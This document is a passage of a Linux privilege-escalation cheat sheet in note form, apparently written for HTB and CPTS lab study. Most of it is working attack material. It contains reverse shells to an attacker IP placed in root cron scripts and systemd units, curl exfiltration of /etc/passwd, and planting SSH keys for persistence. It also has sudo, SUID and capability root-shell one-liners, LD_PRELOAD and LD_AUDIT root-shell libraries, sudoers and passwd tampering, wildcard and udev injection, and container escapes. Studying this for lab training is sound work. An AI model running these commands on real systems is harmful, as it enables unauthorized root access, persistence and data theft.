# Linux Privilege Escalation

#Privesc #Linux #PrivilegeEscalation #SUID #Capabilities #Sudo #CronJobs #KernelExploits #ContainerEscape #SessionHijacking #tmux #screen #linPEAS #pspy #GTFOBins

## What is this?

Elevating from a low-privilege shell to root via misconfigurations, weak permissions, vulnerable services, SUID/SGID abuse, sudo misconfigs, capabilities, cron jobs, or kernel exploits. Goal: root shell or access to root-readable data. Pairs with [[Windows Priv Esc]], [[Password Attacks]], [[Shells & Payloads]].

Common staging dir: `/tmp` or `/dev/shm` (in-memory, no disk writes)

---

## Tools

| Tool | Use |
|------|-----|
| [[Tools/Scanning/linPEAS\|LinPEAS]] | Automated enumeration — finds most common vectors, color-coded output |
| [[Tools/Scanning/pspy\|pspy]] | Monitor processes without root — catch cron jobs, scripts run by root |
| [[Tools/Scanning/linux-exploit-suggester\|linux-exploit-suggester]] | Kernel/sudo/glibc version → CVE suggestions |
| [LinEnum](https://github.com/rebootuser/LinEnum) | Legacy but solid — broad automated enumeration |
| [linuxprivchecker](https://github.com/sleventyeleven/linuxprivchecker) | Python script, good for older systems |
| [GTFOBins](https://gtfobins.github.io/) | Reference for abusing sudo/SUID/capabilities on common binaries |
| [[Tools/Command Shell/tmux\|tmux]] | Hijack a target's detached session for privesc (below); also your own persistent/logged workspace |
| [[Tools/Command Shell/Vim\|Vim / vi]] | GTFO shell escape / sudo / SUID / capabilities — sudo-able editor = instant root |
| [[Tools/Command Shell/nano\|nano]] | GTFO `^R^X` Execute-Command shell; sudo/SUID file read-write to `/etc/passwd`/sudoers |

### Deliver tools to target

```bash
# Python HTTP server on attacker
python3 -m http.server 8080

# On target
wget http://10.10.14.x:8080/linpeas.sh -O /tmp/linpeas.sh
curl http://10.10.14.x:8080/linpeas.sh -o /tmp/linpeas.sh

chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh | tee /tmp/out.txt
```

> [!tip] **Need to pull loot *back* too? Use [[Tools/File Transfer/updog\|updog]] instead of `http.server`.** `python3 -m http.server` is download-only. [[Tools/File Transfer/updog\|updog]] serves *and* receives over one HTTP port, so the same server delivers your tools and catches exfil (hashes, `/etc/shadow`, dumps) with no receiver script.
> ```bash
> # Attacker — serve + receive on one port (default 9090)
> updog -d /tmp/loot -p 8001            # web-server convention: 8001+
>
> # Target — download a tool
> wget http://10.10.14.x:8001/linpeas.sh -O /tmp/linpeas.sh
> # Target — push loot back: POST to /upload with a `file` part AND the required `path` field
> # (the save directory on your side — use the dir you served with -d). Read from updog's source.
> curl -X POST http://10.10.14.x:8001/upload -F "file=@/etc/passwd" -F "path=/tmp/loot"
> ```

---

## Stabilize First — Drop an SSH Key (no password needed)

A raw reverse shell is fragile: no real TTY, dies on a dropped connection, breaks `sudo`/`su`/`vi`. If the box runs SSH (port 22) and you have write access to a user's home, **append your public key to their `~/.ssh/authorized_keys`** — then log in over SSH for a stable, fully-interactive session with **no password**. Public-key auth ignores the account password entirely, so this works even on accounts whose password you don't know (or that have none). It doubles as persistence.

```bash
# 1. On ATTACKER — generate a throwaway keypair
ssh-keygen -t ed25519 -f ./id_key -N ''      # -N '' = no passphrase; creates id_key + id_key.pub
cat id_key.pub                                # copy this line
```

```bash
# 2. On TARGET (from your reverse shell) — drop the PUBLIC key into the victim user's authorized_keys.
#    Create ~/.ssh with correct perms or sshd will silently refuse the key.
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-ed25519 AAAA... attacker' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Targeting a specific user whose home you can write (e.g. after gaining their uid, or a world-writable home):
mkdir -p /home/victim/.ssh && chmod 700 /home/victim/.ssh
echo 'ssh-ed25519 AAAA... attacker' >> /home/victim/.ssh/authorized_keys
chmod 600 /home/victim/.ssh/authorized_keys
chown -R victim:victim /home/victim/.ssh     # ownership must match the user (if you're root/another uid)
```

```bash
# 3. On ATTACKER — log in with the PRIVATE key → stable shell, no password
chmod 600 id_key
ssh -i id_key victim@<target>
```

> [!warning] **Prerequisite: `sshd` must already be listening — key-drop does not start it.** Dropping a key is useless if nothing is on port 22.
> - **Port 22 missing from your scan ≠ SSH off.** It's very often **bound to `127.0.0.1`** or firewalled from the VPN (the shape of HTB *Era*). Confirm on-box first: `ss -tlnp | grep ':22'` or `ps aux | grep sshd`. If it's localhost-only, drop the key and reach it through a **port-forward / pivot** (`ssh -L`, chisel) or an on-box request — you don't need to "turn SSH on." **Full end-to-end chain (foothold → key → tunnel → shell):** [[Class notes/HTB Academy/CPTS v2 (claude)/Pivoting, Tunneling & Port Forwarding#Scenario — Turn a foothold into a stable SSH shell (localhost-bound sshd)|Pivoting → Stable SSH shell scenario]].
> - **Starting the real service needs root.** `systemctl start ssh` and binding **port 22** (privileged, <1024) both require root/sudo — an unprivileged user cannot enable the box's system SSH daemon.
> - **But a non-root user CAN run their *own* `sshd` on a high port** (no sudo), *if the `sshd` binary is present*. It runs as — and only lets in — the invoking user, which is exactly what you want; point every path at somewhere writable:
>   ```bash
>   ssh-keygen -t ed25519 -f /tmp/hk -N ''            # a host key you own
>   /usr/sbin/sshd -p 2222 -h /tmp/hk \
>     -o "PidFile /tmp/sshd.pid" -o "AuthorizedKeysFile /tmp/ak" -o "UsePAM no" -o "StrictModes no"
>   #  put your PUBLIC key in /tmp/ak, then:  ssh -i id_key -p 2222 victim@<target>
>   #  StrictModes no is REQUIRED with a key file under /tmp: without it sshd logs
>   #  "Authentication refused: bad ownership or modes for directory /tmp" (world-writable).
>   #  Verified on OpenSSH 10.5 as a normal user on localhost (fails without it, logs in with it).
>   #  (tunnel 2222 out first if the host firewall blocks it)
>   ```
>   Doubles as persistence. If `sshd` isn't installed at all, skip this — keep the reverse shell plus another persistence method.

> [!warning] `sshd` **rejects keys if permissions are loose**: `~/.ssh` must be `700`, `authorized_keys` `600`, and both owned by that user. A key that "doesn't work" is almost always a perms/ownership problem (check `/var/log/auth.log`), or `PubkeyAuthentication no` / `AuthorizedKeysFile` overridden in `sshd_config`. Root's key goes in `/root/.ssh/authorized_keys`.

> [!warning] **Key works but the session closes instantly** — that's *not* an auth failure. `Last login: … / Never logged in` only prints **after** successful authentication, so if you see it and then get dropped, auth succeeded and a **broken login script** killed the shell. `/etc/profile`, `/etc/profile.d/*.sh`, and `~/.bash_profile`/`~/.profile` are sourced only for **login** shells; if one runs a command that fails (classic: a `lastlog`/`lastlog2` call on a box where it isn't installed) while `set -e`/`errexit` is active, the login shell exits and closes the connection. Sidestep it with a **non-login** shell:
> ```bash
> ssh -t -i id_key victim@<target> bash --noprofile --norc
> ```
> `-t` forces an interactive PTY; `--noprofile --norc` skips `/etc/profile` and the rc files entirely. Confirm the cause from your RCE shell: `grep <victim> /etc/passwd` (odd login shell?) and `grep -rn lastlog /etc/profile /etc/profile.d ~/.bash* 2>/dev/null`.

> [!tip] Related uses of the same primitive: if you can only **read** files (LFI/arbitrary read), grab an existing `~/.ssh/id_rsa`/`id_ed25519` private key and log in as-is. Dropping *your* key is the write-primitive version, and is also listed under [[#Post-Exploitation — Persistence]]. For upgrading a shell you can't SSH-replace, see [[Shells & Payloads]] (TTY upgrade).

---

## Initial Enumeration

### System Info

```bash
uname -a                        # Kernel version + arch
cat /etc/os-release             # Distro + version
cat /proc/version               # Kernel + compiler
hostname
lscpu                           # CPU info
```

### Users & Groups

```bash
id                              # Current user, groups, uid/gid
whoami
cat /etc/passwd                 # All users (look for non-system users with shells)
cat /etc/group                  # Groups + members
cat /etc/sudoers                # If readable — sudo config
sudo -l                         # What can current user run as sudo
last                            # Login history
w                               # Who is logged in
```

### Network

```bash
ip a                            # Interfaces + IPs
ip route                        # Routing table
ss -tulpn                       # Listening ports + processes
netstat -tulpn                  # Alternative
arp -a                          # ARP cache — adjacent hosts
cat /etc/hosts
```

### Processes & Services

```bash
ps aux                          # All processes
ps aux | grep root              # Root-owned processes
top -bn1                        # Snapshot of processes
systemctl list-units --type=service --state=running
```

### Installed Software

```bash
dpkg -l                         # Debian/Ubuntu
rpm -qa                         # RHEL/CentOS
apt list --installed 2>/dev/null
which python python3 perl ruby gcc wget curl nc ncat socat 2>/dev/null
```

### File Systems & Mounts

```bash
df -h
mount                           # Mounted filesystems
cat /etc/fstab                  # Check for NFS mounts, credentials in options
lsblk
```

### Environment

```bash
env
echo $PATH
cat ~/.bash_history
cat ~/.bashrc
cat ~/.bash_profile
```

---

## Sudo Exploitation

### Check sudo rights

```bash
sudo -l
```

**Output patterns and what they mean:**

```text
(ALL : ALL) ALL               → full sudo — su to root with: sudo su
(ALL) NOPASSWD: /usr/bin/vim  → run vim as root, no password
(root) /usr/bin/python3       → run python3 as root
```

### sudo ALL → root

```bash
sudo su
sudo bash
sudo -i
```

### NOPASSWD binary — check GTFOBins

Most common (dedicated deep-dives: [[Tools/Command Shell/Vim|Vim / vi]], [[Tools/Command Shell/nano|nano]]):

```bash
# vim — sudo-able editor = instant root
sudo vim -c ':!/bin/bash'

# nano — ^R^X Execute-Command shell, OR write a privileged file
sudo nano
# then: Ctrl-R, Ctrl-X, then:  reset; sh 1>&0 2>&0
sudo nano /etc/sudoers
# Add: <username> ALL=(ALL) NOPASSWD: ALL

# less / more
sudo less /etc/passwd
# Inside: !/bin/bash

# find
sudo find . -exec /bin/bash \; -quit

# python / python3
sudo python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# perl
sudo perl -e 'exec "/bin/bash";'

# ruby
sudo ruby -e 'exec "/bin/bash"'

# awk
sudo awk 'BEGIN {system("/bin/bash")}'

# nmap (older versions with --interactive)
sudo nmap --interactive
# Inside: !bash

# wget — overwrite /etc/sudoers or /etc/passwd
sudo wget http://10.10.14.x/sudoers -O /etc/sudoers

# tee — write to root-only files
echo "ALL ALL=(ALL) NOPASSWD: ALL" | sudo tee -a /etc/sudoers

# tar — exec via checkpoint
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# zip
sudo zip /tmp/exploit.zip /tmp/exploit -T --unzip-command="sh -c /bin/bash"

# 7z / 7za / 7zr — arbitrary file read as root (tars the file to stdout and back)
LFILE=/etc/shadow; sudo 7z a -ttar -an -so "$LFILE" | 7z e -ttar -si -so
#   ^ needs full argv control. If instead a FIXED root `7z a archive *` globs a dir you
#     can write, plant a `@symlink` listfile — see [[Tools/File Transfer/7-Zip|7-Zip]].

# bash (if version allows -p to preserve SUID)
sudo bash -p
```

### sudo with specific environment — LD_PRELOAD

If `env_keep += LD_PRELOAD` is in sudoers:

```c
// shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>   // setuid/setgid — without it GCC 14+ refuses to compile (implicit declaration = error)

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/shell.so shell.c
sudo LD_PRELOAD=/tmp/shell.so <allowed_command>
```

### sudo shell escape — restricted command with arguments

If sudo allows `(root) /usr/bin/vim /var/log/app.log`, try:
```bash
sudo vim /var/log/app.log -c ':!/bin/bash'
```

---

## SUID / SGID Binaries

### Find SUID/SGID

```bash
find / -perm -u=s -type f 2>/dev/null          # SUID
find / -perm -g=s -type f 2>/dev/null          # SGID
find / -perm /6000 -type f 2>/dev/null         # Both

# Compare against known-good list — anything unusual is worth checking
find / -perm -u=s -type f 2>/dev/null | xargs ls -la
```

### Common SUID exploits via GTFOBins

```bash
# bash (if SUID)
bash -p             # -p preserves EUID — opens root shell if SUID root

# cp — overwrite /etc/passwd or /etc/sudoers
cp /etc/passwd /tmp/passwd.bak
# edit /tmp/passwd.bak to add root user
cp /tmp/passwd.bak /etc/passwd

# find
find . -exec /bin/bash -p \; -quit

# vim / vi — needs a vim built with Python (+python3 in `vim --version`; Kali's default vim
# has neither). Without it, look for vim.nox/vim.gtk3 or another editor.
vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'

# nmap
nmap --interactive   # !bash

# more / less
# Run as SUID, then: !bash

# python
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# env
env -i PATH=/tmp /bin/bash -p

# tee (SUID) — write to root-only files
echo "<root_user_entry>" | tee -a /etc/passwd
```

### Custom SUID binary with path injection

If a custom SUID binary calls a command without full path (e.g. `system("service apache2 start")`):

```bash
# Check for relative path calls (strings on the binary)
strings /path/to/suid_binary | grep -v "/"

# Inject via PATH
cd /tmp
echo '#!/bin/bash' > service
echo '/bin/bash -p' >> service
chmod +x service
export PATH=/tmp:$PATH
/path/to/suid_binary       # runs /tmp/service as root
```

---

## Linux Capabilities

Capabilities grant partial root-level abilities to binaries without full SUID. `cap_setuid+ep` is the key one — allows the binary to change its UID to 0.

### Find capabilities

```bash
getcap -r / 2>/dev/null
```

**Dangerous capabilities:**

| Capability | Risk |
|-----------|------|
| `cap_setuid+ep` | Set UID to 0 → root |
| `cap_setgid+ep` | Set GID to 0 |
| `cap_net_raw+ep` | Sniff traffic, raw sockets |
| `cap_sys_admin+ep` | Near-root — mount, namespace, etc. |
| `cap_dac_override+ep` | Bypass file permission checks (read AND write) |
| `cap_dac_read_search+ep` | Read any file / traverse any dir → `/etc/shadow`, root's SSH keys (e.g. `tar` with it: `tar cf - /etc/shadow \| tar xf - -O`) |
| `cap_chown+ep` | Change ownership of any file |

### Exploiting cap_setuid

```bash
# Python with cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash")'

# perl with cap_setuid+ep
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# ruby with cap_setuid+ep
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'

# nodejs with cap_setuid+ep
node -e 'process.setuid(0); require("child_process").spawn("/bin/bash", {stdio: [0,1,2]})'

# vim with cap_setuid+ep
vim -c ':py3 import os; os.setuid(0); os.execl("/bin/bash", "bash", "-c", "reset; exec bash")'

# gdb with cap_setuid+ep
gdb -q --nx -ex 'python import os; os.setuid(0)' -ex '!bash' -ex quit
```

---

## Cron Jobs

Root cron jobs run scripts as root. If you can write to the script (or a script it calls), you get code execution as root.

### Enumerate cron

```bash
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/
crontab -l                          # Current user's crons
cat /var/spool/cron/crontabs/root   # Root's crontab (if readable)

# Watch for processes running as root (catch jobs not in crontab)
./pspy64
```

### Writable script called by root cron

```bash
# Check permissions on the script
ls -la /path/to/script.sh

# If writable, append a reverse shell
echo 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1' >> /path/to/script.sh

# Or replace entirely
cat > /path/to/script.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.x/9001 0>&1
EOF
```

> [!warning] **`/dev/tcp/host/port` is a bash-ism — `sh`/dash can't parse it, and cron uses `/bin/sh`.**
> `>& /dev/tcp/...` is parsed by *whatever shell reads the line* — and cron's default shell is `/bin/sh` (**dash** on Debian/Ubuntu). So `* * * * * bash -i >& /dev/tcp/...` fails **silently**: dash rejects the line with `Syntax error: Bad fd number` (verified) before running anything, and in a cron context there's no terminal to show the error. Same trap for any `#!/bin/sh` script and any scheduler/`--command` field (custom sudo-able cron tools, `at`).
> **Fix — wrap it so bash parses its own redirection:**
> ```bash
> * * * * * root bash -c 'bash -i >& /dev/tcp/10.10.15.212/9002 0>&1'
> # custom scheduler tool: --command "bash -c 'bash -i >& /dev/tcp/10.10.15.212/9002 0>&1'"
> ```
> The outer dash just execs `bash -c '...'` (a simple command it has no trouble with); the inner bash does the `/dev/tcp` redirection natively. Alternatively put `SHELL=/bin/bash` at the top of the crontab.
> **When a cron shell "won't fire," sanity-check the boring things:** listener actually running (`nc -lvnp 9002`), your VPN IP still current (`ip a` on `tun0`), and the job's timing/permissions.

> [!tip] **Writable *binary* gated by a "signature check"?** Same primitive, one extra hoop: root runs the binary only if it passes a check. If that check is a **grep/existence test rather than a real crypto verify** (`objcopy…asn1parse…grep` with **no** `openssl *-verify` in the `pspy` trace), you graft the expected blob on and skip the key entirely. Full method + HTB Era worked example: [[Exploits/Signature Verification Bypass|Signature Verification Bypass]].

### Writable directory in cron PATH

If `PATH` in `/etc/crontab` includes a world-writable directory before the legitimate binary location:

```bash
# Check PATH order in /etc/crontab
# If /tmp or /home/user is in PATH before /usr/bin:
cat > /tmp/targetscript << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x /tmp/targetscript
# Wait for cron to run → /tmp/rootbash -p gives root shell
```

### Wildcard injection in cron

If a root cron runs: `tar czf /backup/archive.tar.gz /home/user/*`

The wildcard `*` expands in the shell — filenames are treated as arguments:

```bash
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'
cat > shell.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x shell.sh
# Wait for cron → /tmp/rootbash -p
```

Works with: `tar`, `rsync`, `chown`, `chmod`

> [!tip] **`7z`/`7za` wildcard → arbitrary file read.** If the root job archives with 7-Zip (`7z a backup.zip *`) rather than tar, the primitive is different: a filename beginning with **`@`** is read as a *listfile*. Plant `ln -s /root/.ssh/id_rsa id_rsa; touch @id_rsa` at the **top level** of the globbed dir → root's 7z reads the key and echoes it in `... : No more files` errors = file read as root. The `@file` must be a direct glob argument (a subdir plant is recursed as content, no leak). Full treatment, the `--`/`-snl`/version caveats, and the Windows equivalents: [[Tools/File Transfer/7-Zip|7-Zip]].

### Privileged process, attacker-controlled input

Subtler than a writable script: a root cron/script whose **input** — a file or a field inside it — lives somewhere the unprivileged user controls, and the script **re-parses** that input. You don't overwrite the script; you feed it a payload.

```bash
# pspy reveals a root job reading a dir the user owns:
#   UID=0 | timeout 10 /bin/bash -c /opt/renew_cert.sh /home/bill/Certs/broscience.crt
# /opt/renew_cert.sh is world-readable; its last line:
#   /bin/bash -c "mv /tmp/temp.crt /home/bill/Certs/$commonName.crt"
```

`$commonName` is parsed out of *the certificate you supply* and then `bash -c`-re-parsed → command injection as root. The sink shape and the delivery are covered in [[Command Injection]] → *Re-parsed shell string* and [[Tools/Web/openssl|openssl]] → *Abusing a cert-renewal script*. Two things specific to reaching it here:

- **Gate:** the script skips work on a healthy cert (`openssl x509 -checkend 86400` returns 0 → "no need to renew" → exit). Hand it a cert generated with `-days 1` so `checkend` returns non-zero and execution continues. An empty/unparseable file also passes — `openssl` errors, indistinguishable from "expiring" to a bare `$?`.
- **Race:** the job often wipes its input dir each cycle (`rm -r /home/bill/Certs/*`), so drop the payload cert in *just before* the next run; watch the file disappear to learn the interval.

> [!warning] **SUID-shell creation gotchas** — apply to *any* `cp /bin/bash …; chmod +s` payload (the wildcard-cron one above included). Each failure looks like success:
> 1. **`rm -f /tmp/rootbash` first.** `cp` onto an *existing* file reuses that inode and preserves its owner — root's copy inherits **your** ownership, `chmod +s` sets setuid on a file *you* own, and you get a setuid-*yourself* shell that reads perfectly in `ls -la`.
> 2. **`chmod u+s` / `+s` / `4755`, not `g+s`** — `g+s` sets egid 0 only, euid unchanged.
> 3. **Run it `bash -p`.** Bash drops its effective uid on startup unless invoked with `-p`; without it you get a shell that "worked" and is still you.
> 4. **`timeout N` around a cron invocation** makes a reverse shell a live N-second window you must catch. A dropped SUID binary or an SSH key persists — prefer those.
>
> Verify the **mechanism, not the symptom**: `ls -la` for `root root` ownership *and* the `s` bit, then `id` after `/tmp/rootbash -p`.

---

## Writable Files & Paths

### /etc/passwd

If writable, add a root-equivalent user (no shadow password needed — put hash directly in passwd):

```bash
# Generate a password hash
openssl passwd -1 -salt hax p4ssword
# or (the `crypt` module was removed in Python 3.13 — use openssl or mkpasswd there)
python3 -c "import crypt; print(crypt.crypt('p4ssword', '\$1\$hax\$'))"
mkpasswd -m sha-512 p4ssword          # if whois/mkpasswd is installed

# Append new root user
echo 'haxroot:$1$hax$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd

# Or set empty password (if passwd allows it)
echo 'haxroot::0:0:root:/root:/bin/bash' >> /etc/passwd

su haxroot
```

### /etc/shadow

If readable, copy hashes for cracking:

```bash
cat /etc/shadow
# Copy root hash:
hashcat -m 1800 '$6$...' /usr/share/wordlists/rockyou.txt   # sha512crypt
hashcat -m 500  '$1$...' /usr/share/wordlists/rockyou.txt   # md5crypt
# $y$... = yescrypt — the DEFAULT on Debian 11+/Ubuntu 22.04+/Kali. hashcat has no yescrypt mode;
# john's `crypt` format hands it to the system's libcrypt (slow, but it works):
john --format=crypt --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt
```

### /etc/sudoers

If writable:

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
sudo bash
```

> [!warning] A syntax error in `/etc/sudoers` disables sudo for **everyone**, you included. Prefer a new file in a writable `/etc/sudoers.d/`, and check the result with `visudo -c -f <file>` if you can run it.

### Who owns / who can write — enumeration

The discovery step for everything above: find what a given user owns, and what **you** can write.

```bash
# Everything owned by a specific USER — run right after you learn another user's uid,
# to see what they own before pivoting to them (e.g. their scripts, keys, configs)
find / -user marcus -type f 2>/dev/null        # files owned by <user>
find / -user marcus 2>/dev/null                # files + dirs
find / -group devs 2>/dev/null                 # owned by a <group>

# Owned by ME — often the files a root cron/service also reads or runs
find / -user "$(whoami)" -type f -not -path "/proc/*" 2>/dev/null

# The real prize — what I can WRITE (root reads/executes it → privesc)
find / -writable -type f -not -path "/proc/*" 2>/dev/null                # writable files
find / -writable -type d -not -path "/proc/*" 2>/dev/null                # writable DIRS — drop/replace a file inside
find / -user root -writable -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null | grep -v "^/dev"   # root-owned, writable by me
find / -group "$(id -g)" -writable -not -path "/proc/*" 2>/dev/null      # group-writable where I'm in the group
find / -perm -o+w -type f -not -path "/proc/*" 2>/dev/null               # world-writable files
```

> [!tip] `-writable` is a GNU-find extension and resolves against **your effective uid/gid** — the most direct "what can I actually touch" query. On busybox it's absent → fall back to `-perm -o+w` or matching your uid/gid. And a writable **directory** is as good as a writable file when a root process reads from it: you don't need write on the file if you can replace it in a dir you control.

---

## NFS (No Root Squash)

By default NFS squashes the root user — root on the client maps to `nobody` on the server. If `no_root_squash` is set, root on the client IS root on the NFS share.

### Check for no_root_squash

```bash
# On target (if you can read /etc/exports)
cat /etc/exports
# Look for: /share *(rw,no_root_squash)

# From attacker — check showmount
showmount -e <target_ip>
```

### Exploit no_root_squash

On attacker (as root):

```bash
# Mount the export
mkdir /mnt/target_nfs
mount -t nfs <target_ip>:/share /mnt/target_nfs

# Create SUID bash — copy the TARGET's bash onto the share first (from your foothold), then
# chown/chmod it as root from the attacker. Your Kali bash is linked against a newer glibc and
# usually won't even run on the target ("GLIBC_2.xx not found").
#   target:   cp /bin/bash /share/rootbash
#   attacker:
chown root:root /mnt/target_nfs/rootbash
chmod 4755 /mnt/target_nfs/rootbash

# On target — execute
/share/rootbash -p          # root shell
```

---

## PATH Hijacking

A script or binary runs a command without full path (e.g. `service`, `python`, `gcc`) — inject your own version via PATH.

```bash
# Find writable directories in PATH
echo $PATH
ls -la /usr/local/bin /usr/local/sbin

# Create malicious binary
mkdir /tmp/hijack
cat > /tmp/hijack/service << 'EOF'
#!/bin/bash
/bin/bash -p
EOF
chmod +x /tmp/hijack/service

# Prepend to PATH
export PATH=/tmp/hijack:$PATH

# Run the vulnerable binary
/path/to/vulnerable_suid_binary
```

---

## Shared Library Hijacking

### LD_PRELOAD (only via sudo env_keep — not against SUID binaries)

> [!warning] **The dynamic loader ignores this for SUID/SGID binaries.** In secure-execution mode, ld.so ignores `LD_PRELOAD` entries containing a slash, as well as `LD_LIBRARY_PATH` and `LD_AUDIT` (all from `man ld.so`). `LD_PRELOAD=/tmp/x.so <suid_binary>` therefore runs the binary normally. The working case is **sudo** with `env_keep+=LD_PRELOAD` (see *Sudo Exploitation*): sudo runs the command as root *without* secure-exec, so the variable is honoured.

```c
// preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so preload.c
sudo LD_PRELOAD=/tmp/preload.so <allowed_sudo_command>    # needs env_keep+=LD_PRELOAD in sudoers
```

### RPATH / RUNPATH (the SUID-safe variant)

`LD_LIBRARY_PATH` is ignored for SUID binaries, but a **RPATH/RUNPATH baked into the binary** is trusted. If it points at a directory you can write (or a relative path like `$ORIGIN/../lib` you can reach), a library you plant there loads as root:

```bash
readelf -d /path/to/suid_binary | grep -iE 'rpath|runpath'   # e.g. RUNPATH [/opt/app/lib]
ldd /path/to/suid_binary                                      # which libs, resolved where
ls -ld /opt/app/lib                                           # writable by you? → plant lib<name>.so there
# (LD_LIBRARY_PATH itself only helps against a NON-setuid root process whose env you control,
#  or via sudo with env_keep+=LD_LIBRARY_PATH)
```

### LD_AUDIT (LD_PRELOAD Alternative)

`LD_AUDIT` loads a shared library to audit dynamic-linker events. It runs earlier than `LD_PRELOAD` (from `la_version()`), but it is **not** a sudo bypass. sudo's built-in blocklist strips every `LD_*` variable (`initial_badenv_table` in sudoers `env.c`) unless sudoers explicitly lists it in `env_keep`. ld.so also ignores it for SUID binaries. Use it when `env_keep` names `LD_AUDIT` specifically, or against a non-setuid root process whose environment you control.

```c
// audit.c — same technique as LD_PRELOAD but uses la_version() entry point
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
unsigned int la_version(unsigned int v) {
    unsetenv("LD_AUDIT");
    setuid(0); setgid(0);
    system("/bin/bash");
    return v;
}
```

```bash
gcc -fPIC -shared -o /tmp/audit.so audit.c
sudo LD_AUDIT=/tmp/audit.so <allowed_sudo_command>
```

> [!tip] Read the actual `env_keep` list from `sudo -l` (the `env_keep+=` lines). Whatever `LD_*` / `PYTHONPATH` / `PERL5LIB` variable it names is the one to abuse.

### Writable /etc/ld.so.conf.d/

```bash
ls -la /etc/ld.so.conf.d/
# If writable, add a path where you control a library:
echo "/tmp/libs" >> /etc/ld.so.conf.d/evil.conf
# Place the .so in /tmp/libs/ with the same name as a library the SUID binary uses.
# You can't run ldconfig yourself ("Can't create temporary cache file /etc/ld.so.cache~:
# Permission denied", verified). The new path only takes effect when ROOT next runs ldconfig
# (package installs/upgrades do), or immediately for the conf if a root job calls it.
```

---

## systemd Service Abuse

If you can write to a `.service` file or drop a new one into a writable systemd directory, replace `ExecStart` with a shell command. Reload and restart the service as root.

```bash
# Find writable service files
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system \
  -name "*.service" -writable 2>/dev/null

# Check if any service timer runs periodically as root
systemctl list-timers --all

# If you can write to a service file — replace ExecStart
cat /etc/systemd/system/vulnerable.service
# Edit ExecStart line:
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1'

# Or create a new service if /etc/systemd/system is writable:
cat > /etc/systemd/system/evil.service << 'EOF'
[Unit]
Description=Evil

[Service]
Type=simple
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'

[Install]
WantedBy=multi-user.target
EOF

# Reload and start (if you can run systemctl as sudo or service is auto-started)
sudo systemctl daemon-reload
sudo systemctl start evil.service
# Or wait for a timer/reboot if the service is enabled
```

---

## udev Rule Injection

`udev` runs rules as root when hardware events occur. If `/etc/udev/rules.d/` is writable, inject a rule that executes a command.

```bash
# Check if rules directory is writable
ls -la /etc/udev/rules.d/

# Create a rule that runs on any USB/device event:
cat > /etc/udev/rules.d/99-evil.rules << 'EOF'
SUBSYSTEM=="net", RUN+="/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'"
EOF

# Trigger the rule — udev fires on device events
# Method 1: trigger manually — needs root (writes to /sys/.../uevent); only useful via sudo
sudo udevadm trigger

# Method 2: wait for a hardware event (network interface up/down, USB plug)
# Method 3: bounce a network interface — needs CAP_NET_ADMIN (root/sudo), so again only via sudo:
sudo ip link set eth0 down && sudo ip link set eth0 up
# Realistic unprivileged path: wait for a real event (DHCP renew, USB, VM hot-plug, reboot)

# After rule fires:
/tmp/rootbash -p
```

> [!note] udev rules fire as root on device events. The `RUN+=` directive executes the command immediately when the matching event occurs. Works even without a persistent connection as long as a device event triggers.

---

## Container Escape

If this shell is inside a container, escaping to the host **is** the privesc. Quick checks + the two most common instant wins below; the full escape-surface workflow (docker.sock, dangerous capabilities, `release_agent`, sensitive host mounts, K8s pod→node) is its own note.

```bash
# Am I in a container?
ls /.dockerenv; systemd-detect-virt -c; cat /proc/1/cgroup

# docker / lxd group = root-equivalent (both mount host / into a new container)
id | grep -E 'docker|lxd'
docker run -v /:/mnt --rm -it alpine chroot /mnt sh          # docker group

# Privileged container / host disk visible → just mount + chroot
fdisk -l && mkdir /mnt/host && mount /dev/sda1 /mnt/host && chroot /mnt/host
```

> [!note] **Full workflow → [[Techniques/Container Escape|Container Escape]].** Capability triage (`CAP_SYS_ADMIN` release_agent, `CAP_SYS_MODULE`, `CAP_DAC_READ_SEARCH`), mounted `docker.sock` abuse, `core_pattern`, lxd image build, and the Kubernetes pod→node path all live there.

---

## Backup / Sync Software Running as Root

A backup or sync tool (Duplicati, Restic, BorgBackup, UrBackup, Bacula, rsnapshot, a cron `tar`/`rsync`) running as **root** is a privesc primitive in its own right: **backup + restore = arbitrary root-owned file read and write.** You don't need a CVE — you need the tool's own UI/CLI and a source/destination path you can read afterward.

**Find it first.** These tools usually bind a management port to **localhost**, so they're invisible to an external scan — re-enumerate from every shell:

```bash
